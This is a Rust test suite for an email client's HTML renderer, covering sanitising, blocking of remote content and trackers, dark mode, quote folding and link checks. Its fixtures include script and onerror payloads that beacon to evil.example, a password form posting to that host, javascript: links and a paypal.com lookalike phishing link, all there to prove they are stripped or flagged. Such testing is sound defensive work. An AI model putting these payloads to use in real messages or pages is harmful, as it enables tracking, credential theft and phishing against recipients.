//! Evidence tests for the RDR ids whose logic lives in fini-render.
//! Every test that renders uses the real Blitz engine; network tests use a
//! local mock server on 127.0.0.1:0.

mod common;
use common::*;

use fini_mime::ParsedMessage;
use fini_render::darkmode::{DarkCase, DarkToggle, THEME_BG};
use fini_render::links::{classify, LinkAction};
use fini_render::reader::{Body, OpenedBody, ReaderSettings, Services};
use fini_render::remote::{RemoteChoice, RemotePolicy, IP_NOTE};
use fini_render::render::{BlitzEngine, Bitmap, RenderedBody};
use fini_render::resources::ResourceKind;
use fini_render::simplified::SIMPLIFIED_CHIP;
use std::collections::HashSet;
use std::time::Duration;

fn settings() -> ReaderSettings {
    ReaderSettings { width: 400, scale: 1.0, deadline: common::PATIENT, ..Default::default() }
}

fn paint_all(b: &mut OpenedBody) -> Bitmap {
    match &mut b.body {
        Body::Html(r) => {
            let h = r.height().max(1.0).min(4000.0);
            r.paint(0.0, h).unwrap()
        }
        _ => panic!("expected an HTML body"),
    }
}

fn html_text(b: &mut OpenedBody) -> String {
    match &mut b.body {
        Body::Html(r) => r.text(),
        Body::Simplified(d) => d.text(),
        Body::Plain(_) => String::new(),
    }
}

fn http_requests(b: &OpenedBody) -> Vec<String> {
    b.net.requests().into_iter().filter(|u| !u.starts_with("fini-") && !u.starts_with("data:")).collect()
}

// ---- REQ-RDR-03 ------------------------------------------------------------------------------

#[test]
fn rdr_03_sanitiser_removes_constructs_before_renderer() {
    let html = r##"<html><head><base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example/"></head><body>
<script>document.title='x'</script>
<iframe src="https://evil.example/frame"></iframe><frame src="https://evil.example/f2">
<form action="https://evil.example/post"><input name="pw" type="password"><button>Go</button></form>
<embed src="https://evil.example/e.swf"><object data="https://evil.example/o.swf"></object>
<p onclick="steal()" onmouseover="steal()">Hello <a href="javascript:steal()">click</a></p>
<img src="https://example.com/x.png" onerror="steal()" onload="steal()">
<img id="svg" src="data:image/svg+xml,%3Csvg onload='steal()'/%3E">
<div id="cssvg" style="background:url('data:image/svg+xml;base64,PHN2Zz4=')">bg</div>
<img id="png" src="data:image/png;base64,iVBORw0KGgo=">
</body></html>"##;
    let engine = RecordingEngine::default();
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &engine, fetcher: &fetcher, trackers: &t };
    let msg = ParsedMessage::parse(&html_message("a@example.com", html));
    let _b = OpenedBody::open(&msg, &settings(), &RemotePolicy::default(), &svc);
    let passed = engine.seen.lock().unwrap()[0].to_ascii_lowercase();
    for bad in ["<script", "<iframe", "<frame", "<form", "<input", "<button", "<embed", "<object", "<base", "<meta", "onclick", "onmouseover", "onerror", "onload", "javascript:", "image/svg+xml"] {
        assert!(!passed.contains(bad), "renderer received {bad}: {passed}");
    }
    assert!(passed.contains("data:image/png;base64,ivborw0kggo="), "png data URL kept");
    assert!(passed.contains("hello"));
}

// ---- REQ-RDR-04 ------------------------------------------------------------------------------

#[test]
fn rdr_04_no_script_runs_no_title_change_no_request() {
    let html = r#"<html><head><title>Original</title></head><body><p id="t">Body text</p>
<script>document.title = 'Changed'; document.getElementById('t').textContent = 'Changed'; fetch('https://evil.example/beacon');</script>
<img src="x" onerror="document.body.innerHTML='Changed'; new Image().src='https://evil.example/img'">
</body></html>"#;
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let msg = ParsedMessage::parse(&html_message("a@example.com", html));
    let mut b = OpenedBody::open(&msg, &settings(), &RemotePolicy::default(), &svc);
    let text = html_text(&mut b);
    assert!(text.contains("Body text"));
    assert!(!text.contains("Changed"), "script changed the document: {text}");
    assert!(http_requests(&b).is_empty(), "renderer requested {:?}", b.net.requests());
    assert_eq!(fetcher.count(), 0);
}

// ---- REQ-RDR-10 ------------------------------------------------------------------------------

fn all_kinds_fixture(base: &str) -> String {
    let imgs: String = (0..10).map(|i| format!("<img src=\"{base}/img{i}.png\" width=\"40\" height=\"40\">")).collect();
    format!(
        r#"<html><head>
<style>@import url("{base}/import.css"); @font-face {{ font-family: X; src: url({base}/font.woff2); }} .hero {{ background-image: url({base}/bg.png); }}</style>
<link rel="prefetch" href="{base}/prefetch"><link rel="preload" href="{base}/preload.js"><link rel="dns-prefetch" href="//dns.example">
</head><body><div class="hero">Hi</div>{imgs}
<iframe src="{base}/frame.html"></iframe><video src="{base}/v.mp4"></video><audio src="{base}/a.mp3"></audio><object data="{base}/o.bin"></object>
</body></html>"#
    )
}

#[test]
fn rdr_10_unlisted_sender_zero_requests_banner_counts_every_resource() {
    let server = MockServer::start(png(4, 4, [255, 0, 0]));
    let html = all_kinds_fixture(&server.url(""));
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let msg = ParsedMessage::parse(&html_message("news@sender.example", &html));
    let b = OpenedBody::open(&msg, &settings(), &RemotePolicy::default(), &svc);
    // Network capture: nothing reached the server, the fetcher was never called, and the
    // renderer asked only for local schemes.
    std::thread::sleep(Duration::from_millis(100));
    assert!(server.requests().is_empty(), "outbound: {:?}", server.requests());
    assert_eq!(fetcher.count(), 0);
    assert!(http_requests(&b).is_empty());
    // Every listed resource type was found and blocked.
    let s = b.sanitized().unwrap();
    let kinds: HashSet<ResourceKind> = s.resources.iter().map(|r| r.kind).collect();
    for k in [ResourceKind::Image, ResourceKind::CssUrl, ResourceKind::CssImport, ResourceKind::FontFace, ResourceKind::LinkPrefetch, ResourceKind::Iframe, ResourceKind::Video, ResourceKind::Audio, ResourceKind::Object] {
        assert!(kinds.contains(&k), "missing {k:?}");
    }
    assert_eq!(s.resources.iter().filter(|r| r.kind == ResourceKind::Image).count(), 10);
    assert_eq!(s.resources.len(), 20);
    let banner = b.banner.clone().unwrap();
    assert_eq!(banner.blocked, 20);
    assert!(banner.text.starts_with("20 remote resources blocked"));
}

// ---- REQ-RDR-11 ------------------------------------------------------------------------------

fn image_message(from: &str, url: &str) -> ParsedMessage {
    ParsedMessage::parse(&html_message(from, &format!("<p>Logo</p><img src=\"{url}\" width=\"60\" height=\"60\" style=\"display:block\">")))
}

fn red_pixels(b: &mut OpenedBody) -> usize {
    count_near(&paint_all(b), [255, 0, 0], 10)
}

#[test]
fn rdr_11_banner_choices_load_in_place_and_persist() {
    let server = MockServer::start(png(60, 60, [255, 0, 0]));
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let url = server.url("/logo.png");

    // Load once: loads in place; a second message from the same sender stays blocked.
    let mut policy = RemotePolicy::default();
    let mut m1 = OpenedBody::open(&image_message("ann@shop.example", &url), &settings(), &policy, &svc);
    let banner = m1.banner.clone().unwrap();
    assert_eq!(banner.ip_note, Some(IP_NOTE));
    assert!(IP_NOTE.contains("IP address"));
    assert_eq!(banner.choices, [RemoteChoice::LoadOnce, RemoteChoice::AlwaysFromSender, RemoteChoice::AlwaysFromDomain]);
    assert_eq!(red_pixels(&mut m1), 0);
    m1.choose(RemoteChoice::LoadOnce, &mut policy, &svc);
    assert!(red_pixels(&mut m1) > 3000, "image loaded in place");
    let mut m2 = OpenedBody::open(&image_message("ann@shop.example", &url), &settings(), &policy, &svc);
    assert_eq!(red_pixels(&mut m2), 0, "load once is not persistent");

    // Always from this sender: persists for the sender, not for the domain.
    let mut policy = RemotePolicy::default();
    let mut m1 = OpenedBody::open(&image_message("ann@shop.example", &url), &settings(), &policy, &svc);
    m1.choose(RemoteChoice::AlwaysFromSender, &mut policy, &svc);
    assert!(red_pixels(&mut m1) > 3000);
    let mut same_sender = OpenedBody::open(&image_message("ann@shop.example", &url), &settings(), &policy, &svc);
    assert!(red_pixels(&mut same_sender) > 3000);
    assert!(same_sender.banner.is_none());
    let mut other_sender = OpenedBody::open(&image_message("bob@shop.example", &url), &settings(), &policy, &svc);
    assert_eq!(red_pixels(&mut other_sender), 0);

    // Always from this domain: persists for every sender at the domain.
    let mut policy = RemotePolicy::default();
    let mut m1 = OpenedBody::open(&image_message("ann@shop.example", &url), &settings(), &policy, &svc);
    m1.choose(RemoteChoice::AlwaysFromDomain, &mut policy, &svc);
    assert!(red_pixels(&mut m1) > 3000);
    let mut other_sender = OpenedBody::open(&image_message("bob@shop.example", &url), &settings(), &policy, &svc);
    assert!(red_pixels(&mut other_sender) > 3000);
}

// ---- REQ-RDR-12 ------------------------------------------------------------------------------

#[test]
fn rdr_12_allowed_sender_no_cookie_no_referer_tracker_rule() {
    let server = MockServer::start(png(8, 8, [0, 0, 255]));
    let html = format!(
        r##"<p>Receipt</p>
<img src="{a}" width="1" height="1">
<img src="{b}" style="width:2px;height:2px">
<img src="{c}" style="display:none">
<img src="https://tracker.test/open.gif">
<img src="{ok}">"##,
        a = server.url("/attr-1x1.gif"),
        b = server.url("/style-2px.gif"),
        c = server.url("/hidden.gif"),
        ok = server.url("/unsized.png"),
    );
    let mut policy = RemotePolicy::default();
    policy.senders.insert("receipts@shop.example".into());
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let msg = ParsedMessage::parse(&html_message("receipts@shop.example", &html));
    let b = OpenedBody::open(&msg, &settings(), &policy, &svc);
    let seen = server.requests();
    assert_eq!(seen.len(), 1, "only the unsized image is requested: {seen:?}");
    assert_eq!(seen[0].path, "/unsized.png");
    assert!(seen[0].header("Cookie").is_none());
    assert!(seen[0].header("Referer").is_none());
    assert_eq!(seen[0].header("User-Agent"), Some(fini_render::fetch::GENERIC_USER_AGENT));
    assert_eq!(fetcher.count(), 1);
    assert_eq!(b.banner.clone().unwrap().text, "4 trackers blocked");
    assert!(http_requests(&b).is_empty(), "the renderer itself fetched nothing");
}

// ---- REQ-RDR-16 ------------------------------------------------------------------------------

#[test]
fn rdr_16_cid_images_resolve_from_mime_parts_offline() {
    use base64::Engine;
    let red = base64::engine::general_purpose::STANDARD.encode(png(50, 50, [255, 0, 0]));
    let raw = format!(
        "From: a@example.com\r\nSubject: cid\r\nMIME-Version: 1.0\r\nContent-Type: multipart/related; boundary=\"b1\"\r\n\r\n--b1\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Logo below</p><img src=\"cid:logo@mail.example\" width=\"50\" height=\"50\" style=\"display:block\"><img src=\"cid:sig@mail.example\" width=\"50\" height=\"50\" style=\"display:block\">\r\n--b1\r\nContent-Type: image/png\r\nContent-Transfer-Encoding: base64\r\nContent-ID: <logo@mail.example>\r\n\r\n{red}\r\n--b1\r\nContent-Type: image/png\r\nContent-Transfer-Encoding: base64\r\nContent-ID: <sig@mail.example>\r\n\r\n{red}\r\n--b1--\r\n"
    );
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let mut b = OpenedBody::open(&ParsedMessage::parse(raw.as_bytes()), &settings(), &RemotePolicy::default(), &svc);
    assert!(b.banner.is_none(), "cid images are not remote");
    assert_eq!(fetcher.count(), 0);
    assert!(http_requests(&b).is_empty());
    assert_eq!(b.net.requests().iter().filter(|u| u.starts_with("fini-cid:")).count(), 2);
    assert!(red_pixels(&mut b) >= 2 * 2400, "both inline images drawn");
}

// ---- REQ-RDR-08 ------------------------------------------------------------------------------

#[test]
fn rdr_08_renderer_error_shows_simplified_with_chip_others_unaffected() {
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let engine = FailingFor("BREAKME");
    let svc = Services { engine: &engine, fetcher: &fetcher, trackers: &t };
    let bad = ParsedMessage::parse(&html_message("a@example.com", "<h1>Invoice BREAKME</h1><table><tr><td>Total</td><td>$42.00</td></tr></table>"));
    let good = ParsedMessage::parse(&html_message("a@example.com", "<h1>Fine message</h1>"));
    let mut b1 = OpenedBody::open(&bad, &settings(), &RemotePolicy::default(), &svc);
    let mut b2 = OpenedBody::open(&good, &settings(), &RemotePolicy::default(), &svc);
    assert!(b1.simplified_chip());
    assert_eq!(SIMPLIFIED_CHIP, "simplified view");
    let text = html_text(&mut b1);
    assert!(text.contains("Invoice BREAKME") && text.contains("Total $42.00"), "{text}");
    assert!(!b2.simplified_chip());
    assert!(matches!(b2.body, Body::Html(_)));
    assert!(html_text(&mut b2).contains("Fine message"));
}

#[test]
fn rdr_08_render_past_deadline_falls_back() {
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let rows: String = (0..400).map(|i| format!("<tr><td>Line {i}</td><td>${i}.00</td></tr>")).collect();
    let msg = ParsedMessage::parse(&html_message("a@example.com", &format!("<table>{rows}</table>")));
    let s = ReaderSettings { deadline: Duration::from_millis(1), ..settings() };
    let mut b = OpenedBody::open(&msg, &s, &RemotePolicy::default(), &svc);
    assert!(b.simplified_chip());
    assert!(html_text(&mut b).contains("Line 399 $399.00"));
}

// ---- REQ-RDR-13 / REQ-RDR-14 -------------------------------------------------------------------

fn dark_settings() -> ReaderSettings {
    ReaderSettings { dark: true, ..settings() }
}

const DECLARES_DARK: &str = r##"<html><head><meta name="color-scheme" content="light dark"><style>
body, .wrap { background: #ffffff; color: #111111; }
@media (prefers-color-scheme: dark) { body, .wrap { background: #102030 !important; color: #eeeeee !important; } }
</style></head><body><div class="wrap" style="height:200px">Newsletter</div></body></html>"##;
const NO_COLOURS: &str = r##"<div style="height:200px"><p>Plain lightly formatted text.</p></div>"##;
const DESIGNED: &str = r##"<table width="100%" bgcolor="#ffcc00" style="height:150px"><tr><td style="color:#000000">Invoice header</td></tr></table><p style="height:100px">Footer</p>"##;

fn theme_rgb() -> [u8; 3] {
    let h = THEME_BG.trim_start_matches('#');
    [u8::from_str_radix(&h[0..2], 16).unwrap(), u8::from_str_radix(&h[2..4], 16).unwrap(), u8::from_str_radix(&h[4..6], 16).unwrap()]
}

#[test]
fn rdr_13_dark_mode_three_cases() {
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let open = |html: &str| OpenedBody::open(&ParsedMessage::parse(&html_message("a@example.com", html)), &dark_settings(), &RemotePolicy::default(), &svc);

    let mut d = open(DECLARES_DARK);
    assert_eq!(d.dark.as_ref().unwrap().case, DarkCase::DeclaresDark);
    let px = paint_all(&mut d);
    assert!(count_near(&px, [0x10, 0x20, 0x30], 2) > 20_000, "its own dark styles are active");

    let mut n = open(NO_COLOURS);
    assert_eq!(n.dark.as_ref().unwrap().case, DarkCase::NoColours);
    let px = paint_all(&mut n);
    assert!(count_near(&px, theme_rgb(), 2) > 20_000, "theme background");
    assert!(count_near(&px, [255, 255, 255], 2) < 50, "no white background");

    let mut g = open(DESIGNED);
    let plan = g.dark.clone().unwrap();
    assert_eq!(plan.case, DarkCase::Designed);
    assert!(plan.paper_card, "drawn on a light card");
    let px = paint_all(&mut g);
    assert!(count_near(&px, [0xff, 0xcc, 0x00], 2) > 20_000, "own colours unchanged");
    assert!(count_near(&px, [255, 255, 255], 2) > 5_000, "light paper around it");
    assert!(count_near(&px, theme_rgb(), 2) < 50, "no theme background (only anti-aliased text edges)");
}

#[test]
fn rdr_14_original_adapted_toggle_and_default_setting() {
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let msg = ParsedMessage::parse(&html_message("a@example.com", DESIGNED));
    let policy = RemotePolicy::default();
    let mut b = OpenedBody::open(&msg, &dark_settings(), &policy, &svc);
    assert_eq!(b.dark.as_ref().unwrap().toggle, DarkToggle::Original);
    assert!(count_near(&paint_all(&mut b), [0xff, 0xcc, 0x00], 2) > 20_000);
    b.set_dark_toggle(DarkToggle::Adapted, &policy, &svc);
    let px = paint_all(&mut b);
    assert_eq!(count_near(&px, [0xff, 0xcc, 0x00], 2), 0, "re-rendered in theme colours");
    assert!(count_near(&px, theme_rgb(), 2) > 20_000);
    assert!(!b.dark.as_ref().unwrap().paper_card);

    // The setting chooses the state new messages open in.
    let s = ReaderSettings { dark_default: DarkToggle::Adapted, ..dark_settings() };
    let mut fresh = OpenedBody::open(&msg, &s, &policy, &svc);
    assert_eq!(fresh.dark.as_ref().unwrap().toggle, DarkToggle::Adapted);
    assert_eq!(count_near(&paint_all(&mut fresh), [0xff, 0xcc, 0x00], 2), 0);
}

// ---- REQ-RDR-15 (multipart toggle) --------------------------------------------------------------

#[test]
fn rdr_15_multipart_switches_to_text_plain_part() {
    let raw = "From: a@example.com\r\nSubject: alt\r\nMIME-Version: 1.0\r\nContent-Type: multipart/alternative; boundary=\"x\"\r\n\r\n--x\r\nContent-Type: text/plain; charset=utf-8; format=flowed\r\n\r\nPlain part that \r\nflows together.\r\n\r\nSee https://example.com/a\r\n--x\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>HTML part</p>\r\n--x--\r\n";
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let policy = RemotePolicy::default();
    let mut b = OpenedBody::open(&ParsedMessage::parse(raw.as_bytes()), &settings(), &policy, &svc);
    assert!(html_text(&mut b).contains("HTML part"));
    b.show_plain(true, &policy, &svc);
    match &b.body {
        Body::Plain(blocks) => {
            let s = format!("{blocks:?}");
            assert!(s.contains("Plain part that flows together."), "{s}");
            assert!(s.contains("https://example.com/a"));
        }
        _ => panic!("expected the text/plain part"),
    }
}

// ---- REQ-RDR-17 / REQ-RDR-18 ------------------------------------------------------------------

fn links_doc() -> &'static str {
    r#"<div style="margin:0">
<a style="display:block;height:40px" href="https://example.net/login">paypal.com</a>
<a style="display:block;height:40px" href="https://www.paypal.com/signin">paypal.com</a>
<a style="display:block;height:40px" href="https://docs.example.org/guide">Read the guide</a>
<a style="display:block;height:40px" href="mailto:help@example.org">Email us</a>
</div>"#
}

fn link_rows(b: &mut OpenedBody) -> Vec<fini_render::render::LinkHit> {
    let Body::Html(r) = &mut b.body else { panic!("html") };
    // Rows are 40 px tall after the body margin of 8 px.
    (0..4).map(|i| r.link_at(30.0, 8.0 + 20.0 + 40.0 * i as f32).expect("link under point")).collect()
}

#[test]
fn rdr_17_lookalike_text_asks_with_real_target() {
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let mut b = OpenedBody::open(&ParsedMessage::parse(&html_message("a@example.com", links_doc())), &settings(), &RemotePolicy::default(), &svc);
    let hits = link_rows(&mut b);
    match classify(&hits[0].href, &hits[0].text) {
        LinkAction::Confirm { real_host, .. } => assert_eq!(real_host, "example.net"),
        other => panic!("expected a confirmation, got {other:?}"),
    }
    assert_eq!(classify(&hits[1].href, &hits[1].text), LinkAction::Open("https://www.paypal.com/signin".into()));
}

#[test]
fn rdr_18_every_link_goes_to_handler_renderer_never_navigates() {
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let mut b = OpenedBody::open(&ParsedMessage::parse(&html_message("a@example.com", links_doc())), &settings(), &RemotePolicy::default(), &svc);
    let before = html_text(&mut b);
    let hits = link_rows(&mut b);
    let actions: Vec<LinkAction> = hits.iter().map(|h| classify(&h.href, &h.text)).collect();
    assert!(matches!(&actions[2], LinkAction::Open(u) if u == "https://docs.example.org/guide"));
    assert!(matches!(&actions[3], LinkAction::Compose(u) if u == "mailto:help@example.org"));
    // The message is still displayed, unchanged, and the renderer requested nothing.
    assert_eq!(html_text(&mut b), before);
    assert!(http_requests(&b).is_empty());
}

// ---- REQ-RDR-02 (HTML quote styles) ------------------------------------------------------------

fn check_quote_style(html: &str, quoted: &str) {
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let policy = RemotePolicy::default();
    let mut b = OpenedBody::open(&ParsedMessage::parse(&html_message("a@example.com", html)), &settings(), &policy, &svc);
    let collapsed = html_text(&mut b);
    assert!(collapsed.contains("New reply text"));
    assert!(!collapsed.contains(quoted), "quoted text hidden on open: {collapsed}");
    // Activate the control: find it by hit-testing down the card.
    let Body::Html(r) = &mut b.body else { panic!() };
    let h = r.height();
    let mut y = 0.0;
    let mut action = None;
    while y < h {
        // Inside the reader stylesheet's 16 px padding (REQ-RDR-34).
        if let Some(hit) = r.link_at(24.0, y) {
            action = Some(classify(&hit.href, &hit.text));
            break;
        }
        y += 2.0;
    }
    assert_eq!(action, Some(LinkAction::ExpandQuotes));
    b.expand_quotes(&policy, &svc);
    assert!(html_text(&mut b).contains(quoted), "quoted text in full after the control");
}

#[test]
fn rdr_02_gmail_quote_collapsed_then_expanded() {
    check_quote_style(
        r#"<div>New reply text</div><div class="gmail_quote"><div class="gmail_attr">On Tue, 8 Dec 2026, Ann wrote:</div><blockquote class="gmail_quote">Earlier Gmail message body</blockquote></div>"#,
        "Earlier Gmail message body",
    );
}

#[test]
fn rdr_02_outlook_divrplyfwdmsg_collapsed_then_expanded() {
    check_quote_style(
        r#"<div>New reply text</div><hr style="display:inline-block;width:98%"><div id="divRplyFwdMsg" dir="ltr"><b>From:</b> Ann<br><b>Sent:</b> Tuesday</div><div>Earlier Outlook message body</div>"#,
        "Earlier Outlook message body",
    );
}

#[test]
fn rdr_02_plain_text_quote_starts_collapsed() {
    let raw = "From: a@example.com\r\nSubject: re\r\nContent-Type: text/plain\r\n\r\nNew reply text\r\n\r\nOn Tue, Ann wrote:\r\n> Earlier plain message body\r\n";
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let b = OpenedBody::open(&ParsedMessage::parse(raw.as_bytes()), &settings(), &RemotePolicy::default(), &svc);
    let Body::Plain(blocks) = &b.body else { panic!("plain") };
    assert!(blocks.iter().any(|x| matches!(x, fini_mime::text::TextBlock::Quote { paragraphs, .. } if paragraphs[0].text == "Earlier plain message body")));
}

// ---- REQ-RDR-28 (reading order, logic) ---------------------------------------------------------

#[test]
fn rdr_28_body_text_in_document_order() {
    let fetcher = CountingFetcher::default();
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &fetcher, trackers: &t };
    let html = r##"<style>.x{color:red}</style><table><tr><td><h1>Invoice 1042</h1></td><td align="right">Due 1 Jan</td></tr><tr><td>Consulting</td><td>$900.00</td></tr><tr><td>Total</td><td>$990.00</td></tr></table><p>Thank you.</p>"##;
    let mut b = OpenedBody::open(&ParsedMessage::parse(&html_message("a@example.com", html)), &settings(), &RemotePolicy::default(), &svc);
    assert_eq!(html_text(&mut b), "Invoice 1042 Due 1 Jan Consulting $900.00 Total $990.00 Thank you.");
}

// ---- Retina scale: height, hit-testing and width ------------------------------------------------
//
// The app renders at scale 2 on Retina. Blitz lays out in CSS px and applies
// the scale only when painting, so the logical height and hit points must not
// be scaled again: before this, a scale-2 body measured half its height (cut
// off) and every click was tested at twice its coordinates.

const TALL_WITH_LINK: &str = r#"<div style="height:1500px">Tall</div><a href="https://example.org/end" style="display:block;height:40px">End</a>"#;

fn open_at(html: &str, width: u32, scale: f32, fetcher: &CountingFetcher) -> OpenedBody {
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher, trackers: &t };
    OpenedBody::open(&ParsedMessage::parse(&html_message("a@example.com", html)), &ReaderSettings { width, scale, deadline: common::PATIENT, ..Default::default() }, &RemotePolicy::default(), &svc)
}

#[test]
fn retina_scale_height_is_the_full_content_height() {
    let f = CountingFetcher::default();
    let mut one = open_at(TALL_WITH_LINK, 400, 1.0, &f);
    let mut two = open_at(TALL_WITH_LINK, 400, 2.0, &f);
    let (Body::Html(a), Body::Html(b)) = (&mut one.body, &mut two.body) else { panic!("html") };
    // 16 px padding (the reader stylesheet, REQ-RDR-34), 1500 px block, 40 px link.
    assert!((a.height() - 1572.0).abs() < 1.0, "scale 1: {}", a.height());
    assert!((b.height() - a.height()).abs() < 1.0, "scale 2 must measure the same logical height, got {} vs {}", b.height(), a.height());
    // The painted bitmap covers all of it, in device pixels.
    let h = b.height();
    let bm = b.paint(0.0, h).unwrap();
    assert_eq!(bm.height, (h * 2.0).ceil() as u32);
}

#[test]
fn retina_scale_link_at_hits_the_drawn_position() {
    let f = CountingFetcher::default();
    let mut b = open_at(TALL_WITH_LINK, 400, 2.0, &f);
    let Body::Html(r) = &mut b.body else { panic!("html") };
    // The link is drawn from y = 8 + 1500 to 1548, in logical px.
    assert_eq!(r.link_at(20.0, 1528.0).map(|h| h.href).as_deref(), Some("https://example.org/end"));
    assert!(r.link_at(20.0, 764.0).is_none(), "half the coordinates is the tall block, not the link");
}

#[test]
fn set_width_relayouts_in_place_without_fetching_again() {
    let f = CountingFetcher::default();
    let html = format!("<img src=\"https://img.vendor-cdn.com/hero.png\" style=\"display:block\"><p style=\"font-size:20px\">{}</p>", "word ".repeat(200));
    let t = trackers();
    let svc = Services { engine: &BlitzEngine, fetcher: &f, trackers: &t };
    let mut policy = RemotePolicy::default();
    let mut b = OpenedBody::open(&ParsedMessage::parse(&html_message("a@example.com", &html)), &ReaderSettings { width: 900, scale: 2.0, deadline: common::PATIENT, ..Default::default() }, &policy, &svc);
    b.choose(RemoteChoice::LoadOnce, &mut policy, &svc);
    let fetched = f.count();
    assert_eq!(fetched, 1);
    let Body::Html(r) = &mut b.body else { panic!("html") };
    let wide = r.height();
    assert!(b.set_width(450, &policy, &svc));
    assert_eq!(b.width(), 450);
    let Body::Html(r) = &mut b.body else { panic!("html") };
    assert!(r.height() > wide + 100.0, "narrower wraps taller: {} vs {wide}", r.height());
    assert_eq!(f.count(), fetched, "a width change fetches nothing again");
    assert!(b.banner.is_none(), "the load-once choice survives the relayout");
    assert!(!b.set_width(450, &policy, &svc), "same width: nothing to do");
}

#[test]
fn email_wider_than_its_column_is_laid_out_at_its_own_width() {
    let f = CountingFetcher::default();
    let html = r#"<table width="600" style="width:600px"><tr><td><a href="https://example.org/right" style="display:block;margin-left:500px;height:40px">Right</a></td></tr></table>"#;
    let mut b = open_at(html, 400, 2.0, &f);
    let Body::Html(r) = &mut b.body else { panic!("html") };
    let w = r.layout_width().expect("Blitz reports its layout width");
    assert!(w >= 600 && w <= 640, "laid out at the table's own width, not clipped to 400: {w}");
    // Its right side is laid out, so a link there is hit in laid-out px.
    assert_eq!(r.link_at(540.0, 30.0).map(|h| h.href).as_deref(), Some("https://example.org/right"));
    // An email that fits keeps the column's width.
    let mut fits = open_at("<p>Short</p>", 400, 2.0, &f);
    let Body::Html(r) = &mut fits.body else { panic!("html") };
    assert_eq!(r.layout_width(), Some(400));
}
